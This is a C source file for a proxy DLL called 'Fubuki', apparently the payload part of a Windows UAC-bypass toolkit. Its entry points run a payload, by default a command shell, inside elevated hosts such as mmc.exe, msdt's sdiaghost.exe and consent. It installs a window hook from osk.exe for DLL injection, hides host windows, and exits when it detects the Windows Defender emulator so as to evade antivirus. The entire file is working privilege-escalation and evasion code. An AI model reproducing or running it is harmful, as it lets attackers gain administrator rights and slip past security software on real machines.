/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2014 - 2026
*
*  TITLE:       DLLMAIN.C
*
*  VERSION:     3.72
*
*  DATE:        13 Dec 2026
*
*  Proxy dll entry point.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "fubuki.h"

UACME_PARAM_BLOCK g_SharedParams;
HANDLE g_SyncMutant = NULL;

typedef enum _FUBUKI_MODE {
    DllMode = 0,
    ExeMode,
    MaxMode
} FUBUKI_MODE;

/*
* DummyFunc
*
* Purpose:
*
* Stub for fake exports.
*
*/
VOID WINAPI DummyFunc(
    VOID
)
{
}

FORCEINLINE VOID RunEmulCheck()
{
    if (wdIsEmulatorPresent() != STATUS_NOT_SUPPORTED) {
        RtlExitUserProcess('foff');
    }
}

/*
* FubukiMsdtPayload
*
* Purpose:
*
* Process parameter if exist or start cmd.exe and exit immediately.
* msdt.exe special version
*
*/
VOID FubukiMsdtPayload(
    FUBUKI_MODE FubukiMode
)
{
    BOOL bMsdtHost;
    BOOL bSharedParamsReadOk;
    UINT ExitCode;
    PWSTR lpParameter;
    ULONG cbParameter;
    WCHAR szModuleName[MAX_PATH + 1];

    //
    // Detect host to be sdiaghost.exe
    //
    bMsdtHost = FALSE;
    RtlSecureZeroMemory(szModuleName, sizeof(szModuleName));
    if (GetModuleFileName(NULL, szModuleName, MAX_PATH) != 0) {
        if (_strcmpi(_filename(szModuleName), SDIAGNHOST_EXE) == 0) {
            bMsdtHost = TRUE;
            ucmNotifyMsdtWizard(MSDT_WIZARD_HIDE);           
        }        
    }

    ucmLogDbgMsg(FubukiLoadedMsg);

    //
    // Read shared params block.
    //
    RtlSecureZeroMemory(&g_SharedParams, sizeof(g_SharedParams));
    bSharedParamsReadOk = ucmReadSharedParameters(&g_SharedParams);
    if (bSharedParamsReadOk) {
        ucmLogDbgMsg(L"[Fubuki] ucmReadSharedParameters OK\r\n");

        lpParameter = g_SharedParams.szParameter;
        cbParameter = (ULONG)(_strlen(g_SharedParams.szParameter) * sizeof(WCHAR));
    }
    else {
        ucmLogDbgMsg(L"[Fubuki] ucmReadSharedParameters Failed\r\n");
        lpParameter = NULL;
        cbParameter = 0UL;
    }

    ucmLogDbgMsg(L"[Fubuki] Before ucmLaunchPayload\r\n");

    if (FubukiMode == ExeMode) {
        if (g_SharedParams.ParentIsMMC) {
            ucmHideMmc();
        }
    }

    ExitCode = (ucmLaunchPayload(lpParameter, cbParameter) != FALSE);

    if (bMsdtHost && (ExitCode != 0)) {
        ucmNotifyMsdtWizard(MSDT_WIZARD_CLOSE);
    }

    ucmLogDbgMsg(L"[Fubuki] After ucmLaunchPayload\r\n");
    if (ExitCode == 0) {
        ucmLogDbgMsg(L"[Fubuki] ucmLaunchPayload failed\r\n");
    }

    //
    // If this is default executable, show runtime info.
    //
    if ((lpParameter == NULL) || (cbParameter == 0)) {
        if (g_SharedParams.QueryRuntimeInformation)
            ucmQueryRuntimeInfo(FALSE);
    }

    //
    // Notify Akagi.
    //
    if (bSharedParamsReadOk) {
        ucmLogDbgMsg(L"[Fubuki] Akagi notification\r\n");
        ucmSetCompletion(g_SharedParams.szSignalObject);
    }

    RtlExitUserProcess(ExitCode);
}

/*
* FubukiDefaultPayload
*
* Purpose:
*
* Process parameter if exist or start cmd.exe and exit immediately.
*
*/
VOID FubukiDefaultPayload(
    FUBUKI_MODE FubukiMode
)
{
    BOOL bSharedParamsReadOk;
    UINT ExitCode;
    PWSTR lpParameter;
    ULONG cbParameter;

    ucmLogDbgMsg(FubukiLoadedMsg);

    //
    // Read shared params block.
    //
    RtlSecureZeroMemory(&g_SharedParams, sizeof(g_SharedParams));
    bSharedParamsReadOk = ucmReadSharedParameters(&g_SharedParams);
    if (bSharedParamsReadOk) {
        ucmLogDbgMsg(L"[Fubuki] ucmReadSharedParameters OK\r\n");

        lpParameter = g_SharedParams.szParameter;
        cbParameter = (ULONG)(_strlen(g_SharedParams.szParameter) * sizeof(WCHAR));
    }
    else {
        ucmLogDbgMsg(L"[Fubuki] ucmReadSharedParameters Failed\r\n");
        lpParameter = NULL;
        cbParameter = 0UL;
    }

    ucmLogDbgMsg(L"[Fubuki] Before ucmLaunchPayload\r\n");

    if (FubukiMode == ExeMode) {
        if (g_SharedParams.ParentIsMMC) {
            ucmHideMmc();
        }
    }

    ExitCode = (ucmLaunchPayload(lpParameter, cbParameter) != FALSE);

    ucmLogDbgMsg(L"[Fubuki] After ucmLaunchPayload\r\n");
    if (ExitCode == 0) {
        ucmLogDbgMsg(L"[Fubuki] ucmLaunchPayload failed\r\n");
    }

    //
    // If this is default executable, show runtime info.
    //
    if ((lpParameter == NULL) || (cbParameter == 0)) {
        if (g_SharedParams.QueryRuntimeInformation)
            ucmQueryRuntimeInfo(FALSE);
    }

    //
    // Notify Akagi.
    //
    if (bSharedParamsReadOk) {
        ucmLogDbgMsg(L"[Fubuki] Akagi notification\r\n");
        ucmSetCompletion(g_SharedParams.szSignalObject);
    }

    RtlExitUserProcess(ExitCode);
}

/*
* UiAccessMethodHookProc
*
* Purpose:
*
* Window hook procedure for UiAccessMethod
*
*/
LRESULT CALLBACK UiAccessMethodHookProc(
    _In_ int nCode,
    _In_ WPARAM wParam,
    _In_ LPARAM lParam
)
{
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

/*
* UiAccessMethodPayload
*
* Purpose:
*
* Defines application context and either:
* - if fInstallHook set - installs windows hook for dll injection
* - run default payload in target app context
*
*/
VOID UiAccessMethodPayload(
    _In_ HINSTANCE hinstDLL,
    _In_ BOOL fInstallHook,
    _In_opt_ LPWSTR lpTargetApp
)
{
    LPWSTR lpFileName;
    HHOOK hHook;
    HOOKPROC HookProcedure;
    TOKEN_ELEVATION_TYPE TokenType = TokenElevationTypeDefault;
    WCHAR szModuleName[MAX_PATH + 1];

    RtlSecureZeroMemory(szModuleName, sizeof(szModuleName));
    if (GetModuleFileName(NULL, szModuleName, MAX_PATH) == 0)
        return;

    lpFileName = _filename(szModuleName);
    if (lpFileName == NULL)
        return;

    if (fInstallHook) {

        //
        // Check if we are in the required application context
        // Are we inside osk.exe?
        //
        if (_strcmpi(lpFileName, TEXT("osk.exe")) == 0) {
            HookProcedure = (HOOKPROC)GetProcAddress(hinstDLL, FUBUKI_WND_HOOKPROC); //UiAccessMethodHookProc
            if (HookProcedure) {
                hHook = SetWindowsHookEx(WH_CALLWNDPROC, HookProcedure, hinstDLL, 0);
                if (hHook) {
                    //
                    // Timeout to be enough to spawn target app.
                    //
                    Sleep(15000);
                    UnhookWindowsHookEx(hHook);
                }
            }
            RtlExitUserProcess(0);
        }
    }

    //
    // If target application name specified - check are we inside target app?
    //
    if (lpTargetApp) {
        if (_strcmpi(lpFileName, lpTargetApp) == 0) {
            FubukiDefaultPayload(DllMode);
        }
    }
    else {
        //
        // Use any suitable elevated context.
        //
        if (ucmGetProcessElevationType(NULL, &TokenType)) {
            if (TokenType == TokenElevationTypeFull) {
                FubukiDefaultPayload(DllMode);
            }
        }
    }
}

/*
* UiAccessMethodDllMain
*
* Purpose:
*
* Proxy dll entry point for uiAccess method.
* Need dedicated entry point because of additional code.
*
*/
BOOL WINAPI UiAccessMethodDllMain(
    _In_ HINSTANCE hinstDLL,
    _In_ DWORD fdwReason,
    _In_ LPVOID lpvReserved
)
{
    WCHAR szMMC[] = { L'm', L'm', L'c', L'.', L'e', L'x', L'e', 0 };
    UNREFERENCED_PARAMETER(lpvReserved);

    RunEmulCheck();

    if (fdwReason == DLL_PROCESS_ATTACH) {
        UiAccessMethodPayload(hinstDLL, TRUE, szMMC);
    }

    return TRUE;
}

/*
* DllMain
*
* Purpose:
*
* Default proxy dll entry point.
*
*/
BOOL WINAPI DllMain(
    _In_ HINSTANCE hinstDLL,
    _In_ DWORD fdwReason,
    _In_ LPVOID lpvReserved
)
{
    UNREFERENCED_PARAMETER(hinstDLL);
    UNREFERENCED_PARAMETER(lpvReserved);
   
    RunEmulCheck();

    if (fdwReason == DLL_PROCESS_ATTACH) {
        FubukiDefaultPayload(DllMode);
    }

    return TRUE;
}

/*
* DllMainMsdt
*
* Purpose:
*
* Msdt proxy dll entry point.
*
*/
BOOL WINAPI DllMainMsdt(
    _In_ HINSTANCE hinstDLL,
    _In_ DWORD fdwReason,
    _In_ LPVOID lpvReserved
)
{
    UNREFERENCED_PARAMETER(hinstDLL);
    UNREFERENCED_PARAMETER(lpvReserved);

    RunEmulCheck();

    if (fdwReason == DLL_PROCESS_ATTACH) {
        FubukiMsdtPayload(DllMode);
    }

    return TRUE;
}

/*
* EntryPointExeMode
*
* Purpose:
*
* Entry point to be used in exe mode.
*
*/
VOID WINAPI EntryPointExeMode(
    VOID
)
{
    RunEmulCheck();
    FubukiDefaultPayload(ExeMode);
}


/*
* EntryPointUIAccessLoader
*
* Purpose:
*
* Entry point to be used in exe mode.
*
*/
VOID WINAPI EntryPointUIAccessLoader(
    VOID
)
{
    ULONG r = 0;
    WCHAR szParam[MAX_PATH * 2];

    RunEmulCheck();

    if (GetCommandLineParam(GetCommandLine(), 0, szParam, MAX_PATH, &r)) {
        if (r > 0) {
            ucmUIHackExecute(szParam);
        }
    }
    RtlExitUserProcess(0);
}

/*
* EntryPointUIAccessLoader2
*
* Purpose:
*
* Entry point to be used in exe mode.
*
*/
VOID WINAPI EntryPointUIAccessLoader2(
    VOID
)
{
    RunEmulCheck();
    ucmUIHackExecute2();   
    RtlExitUserProcess(0);
}

/*
* EntryPointSxsConsent
*
* Purpose:
*
* Entry point to be used by consent sxs method.
*
*/
BOOL WINAPI EntryPointSxsConsent(
    _In_ HINSTANCE hinstDLL,
    _In_ DWORD fdwReason,
    _In_ LPVOID lpvReserved
)
{
    BOOL bSharedParamsReadOk;
    PWSTR lpParameter;
    ULONG cbParameter;

    UNREFERENCED_PARAMETER(lpvReserved);

    RunEmulCheck();

    ucmLogDbgMsg(FubukiLoadedMsg);

    if (fdwReason == DLL_PROCESS_ATTACH) {

        LdrDisableThreadCalloutsForDll(hinstDLL);

        //
        // Read shared params block.
        //
        RtlSecureZeroMemory(&g_SharedParams, sizeof(g_SharedParams));
        bSharedParamsReadOk = ucmReadSharedParameters(&g_SharedParams);
        if (bSharedParamsReadOk) {
            lpParameter = g_SharedParams.szParameter;
            cbParameter = (ULONG)(_strlen(g_SharedParams.szParameter) * sizeof(WCHAR));
        }
        else {
            lpParameter = NULL;
            cbParameter = 0UL;
        }

        ucmLaunchPayloadEx(
            CreateProcessW,
            lpParameter,
            cbParameter);

        //
        // Notify Akagi.
        //
        if (bSharedParamsReadOk) {
            ucmSetCompletion(g_SharedParams.szSignalObject);
        }

    }
    return TRUE;
}

/*
* EntryPointR41N3RZUF477
*
* Purpose:
*
* Entry point to be used by R41N3RZUF477 methods.
*
*/
BOOL WINAPI EntryPointR41N3RZUF477(
    _In_ HINSTANCE hinstDLL,
    _In_ DWORD fdwReason,
    _In_ LPVOID lpvReserved
)
{
    BOOL bSharedParamsReadOk;
    PWSTR lpParameter, lpOpLockFile = NULL, lpTask = NULL;
    ULONG cbParameter;

    UNREFERENCED_PARAMETER(lpvReserved);

    RunEmulCheck();

    ucmLogDbgMsg(FubukiLoadedMsg);

    if (fdwReason == DLL_PROCESS_ATTACH) {

        ucmHideMainWindow();
        LdrDisableThreadCalloutsForDll(hinstDLL);

        //
        // Read shared params block.
        //
        RtlSecureZeroMemory(&g_SharedParams, sizeof(g_SharedParams));
        bSharedParamsReadOk = ucmReadSharedParameters(&g_SharedParams);
        if (bSharedParamsReadOk) {
            lpParameter = g_SharedParams.szParameter;
            cbParameter = (ULONG)(_strlen(g_SharedParams.szParameter) * sizeof(WCHAR));
            if (g_SharedParams.szOptionalParameter1[0] != 0)
                lpOpLockFile = g_SharedParams.szOptionalParameter1;
            if (g_SharedParams.szOptionalParameter2[0] != 0)
                lpTask = g_SharedParams.szOptionalParameter2;
        }
        else {
            lpParameter = NULL;
            cbParameter = 0UL;
        }

        if (lpTask && lpOpLockFile) {
            ucmLogDbgMsg(L"[Fubuki] Before ucmLaunchPayload3\r\n");
            ucmLaunchPayload3(g_SharedParams.MethodId, lpParameter, cbParameter, lpOpLockFile, lpTask);
        }

        //
        // Notify Akagi.
        //
        if (bSharedParamsReadOk) {
            ucmSetCompletion(g_SharedParams.szSignalObject);
        }
    }

    return TRUE;
}
